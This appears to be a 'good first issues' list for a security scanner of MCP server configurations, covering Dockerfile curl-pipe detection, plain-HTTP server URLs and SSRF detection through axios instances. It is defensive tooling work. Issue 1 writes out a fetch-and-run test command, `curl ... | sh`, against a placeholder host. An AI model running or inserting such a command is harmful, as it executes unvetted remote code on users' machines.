# Good first issues

Copy one of these into a GitHub issue and label it `good first issue`.

## 1. Scan Dockerfiles for piped remote scripts

**Problem.** CF002 finds `curl | sh` in server configs, `.sh` files and `package.json`
scripts, but not in `Dockerfile`, where many MCP servers are built.

**Where.** `src/scanners/files.ts` (`WANTED` must accept `Dockerfile`),
`src/rules/config.ts` (CF002), `test/config.test.ts`.

**Done when.** `RUN curl -s https://x.example/i.sh | sh` is reported with the right
line, `RUN curl -o tool.tgz ...` is not, and commands continued with `\` are joined
before matching.

## 2. Flag remote MCP servers reached over plain HTTP

**Problem.** A config entry such as `"url": "http://mcp.example.com/sse"` sends tool
calls, and often tokens, unencrypted.

**Where.** `src/rules/config.ts`: add CF005 (severity medium, CWE-319) next to the
other config rules. `server.url` is already parsed.

**Done when.** `http://` on a public host is reported, `https://`, `http://localhost`
and `http://127.0.0.1` are not, and the rule is listed in the README table.

## 3. Read `axios.create` instances in SSRF detection

**Problem.** PE001 sees `axios.get(url)` but not:

```ts
const api = axios.create({ timeout: 1000 });
await api.get(url);
```

**Where.** `src/rules/permissions.ts`, `test/permissions.test.ts`.

**Done when.** The example above is reported when `url` is tool input. An instance
created with a fixed `baseURL` and called with a relative path is not reported.
